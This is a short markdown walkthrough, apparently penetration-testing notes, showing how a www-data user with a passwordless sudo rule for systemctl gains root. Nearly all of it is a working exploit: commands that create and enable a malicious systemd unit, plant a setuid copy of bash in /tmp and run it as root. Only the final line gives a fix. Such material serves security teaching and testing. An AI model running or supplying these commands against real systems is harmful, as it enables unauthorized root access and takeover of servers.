# Example: Linux web server to root

```bash
id                                  # uid=33(www-data)
sudo -l                             # (root) NOPASSWD: /usr/bin/systemctl
```

`systemctl` is in GTFOBins. Create a unit that copies a shell:

```bash
TF=$(mktemp).service
cat > "$TF" <<'UNIT'
[Service]
Type=oneshot
ExecStart=/bin/sh -c 'cp /bin/bash /tmp/rootsh && chmod +s /tmp/rootsh'
[Install]
WantedBy=multi-user.target
UNIT
sudo /usr/bin/systemctl link "$TF"
sudo /usr/bin/systemctl enable --now "$TF"
/tmp/rootsh -p
```

Fix: remove the `NOPASSWD` rule or restrict it to specific unit names.
